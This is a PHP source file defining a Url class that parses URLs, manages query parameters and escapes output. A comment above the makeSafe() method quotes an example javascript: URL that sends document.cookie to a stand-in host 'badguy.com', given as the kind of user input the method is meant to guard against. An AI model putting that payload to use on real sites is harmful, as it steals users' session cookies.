<?php
// File Url.php - Class for building and manipulating URLs
//
// Copyright (c) 2012 Andrew Fisher, WeybridgePC
// Contact the author and copyright holder at http://www.atf.me.uk/
namespace atf\Core;

class Url extends AnObject
{ private $queryString = array();
  private $baseUrl = '';

  public function __construct( $url = '' )
  { $components = parse_url( $url );
    if (isset($components['path'])) $this->baseUrl = $components['path'];
    if (isset($components['query']))
    { foreach (explode( '&', $components['query']) as $keyValuePair)
      { if (strpos( $keyValuePair, '=' ) !== false)
        { list($key,$value) = explode( '=', $keyValuePair );
          $this->queryString[urldecode($key)] = urldecode( $value );
        }
        else $this->queryString[urldecode($keyValuePair)] = '';
    } }
    for ($i = 1; $i < func_num_args(); $i += 2)
      $this->queryString[ func_get_arg( $i ) ] = func_get_arg( $i + 1 );
  }

  static public function newAbs( $url = '' )
  { $url = new Url( $url );
    for ($i = 1; $i < func_num_args(); $i += 2)
      $url->queryString[ func_get_arg( $i ) ] = func_get_arg( $i + 1 );
    if (!$url->baseUrl) $url->baseUrl = $_SERVER['SCRIPT_NAME'];
    return $url;
  }    

    public function add( $arg, $value )
    {   assert( (func_num_args() % 2) == 0 );
        for ($i = 0; $i < func_num_args(); $i += 2)
            $this->queryString[func_get_arg($i)] = (string) func_get_arg($i+1);
        return $this;
    }

  public function __toString()
  { $url = $this->baseUrl;
    if (empty($this->queryString))
      // Note we avoid returning a completely empty string.
      return $url ? $url : $_SERVER['SCRIPT_NAME'];
    return $url . '?' . http_build_query( $this->queryString );
  }

  public function asAttribute()
  { return '"' . htmlspecialchars( (string) $this ) . '"';
  }

  // =====================================================================================
  // U r l -> M a k e S a f e
  // ========================
  // Forces the URL to a form safe for use in an HREF or SRC attribute.
  // This is for use in cases where the URL is derived from user input and we need to
  // protect ourselves from cases such as user input resulting in a URL like
  //      javascript:var x=new XMLHttpRequest();x.open("GET","//badguy.com/?x="+
  //                                                       document.cookie,true);x.send();
  public function makeSafe()
  { // At the time of writing, class Url doesn't allow a change of protocol, so no
    // precautions need be taken.
    return $this;
  }

  public function urlEncoded()
  { return urlencode( (string) $this );
  }
}
?>
